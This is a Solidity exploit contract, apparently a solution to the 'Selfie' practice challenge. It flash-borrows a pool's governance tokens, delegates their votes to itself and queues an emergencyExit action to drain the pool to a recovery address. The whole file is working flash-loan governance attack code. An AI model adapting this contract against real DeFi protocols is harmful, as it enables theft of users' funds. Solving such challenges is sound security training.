// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";
import {SimpleGovernance} from "./SimpleGovernance.sol";
import {SelfiePool} from "./SelfiePool.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface IVotes {
    function delegate(address account) external;
}

contract AttackSelfie is IERC3156FlashBorrower {

    SelfiePool pool;
    SimpleGovernance governance;
    IERC20 token;
    uint256 public actionId;

    constructor(
        address _pool,
        address _governance,
        address _token
    ) {
        pool = SelfiePool(_pool);
        governance = SimpleGovernance(_governance);
        token = IERC20(_token);
    }

    function attack(address recovery) external {
        uint256 amount = token.balanceOf(address(pool));

        pool.flashLoan(
            IERC3156FlashBorrower(address(this)),
            address(token),
            amount,
            abi.encode(recovery)
        );
    }

    function onFlashLoan(
        address initiator,
        address _token,
        uint256 _amount,
        uint256 fee,
        bytes calldata _data
    ) external returns (bytes32) {

        address recovery = abi.decode(_data, (address));

        IVotes(address(token)).delegate(address(this));

       bytes memory data = abi.encodeWithSignature(
       "emergencyExit(address)",
       recovery
       );

        actionId = governance.queueAction(
            address(pool),
            0,
            data
        );

        require(
            token.approve(address(pool), _amount + fee),
            "Approval failed"
        );

        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}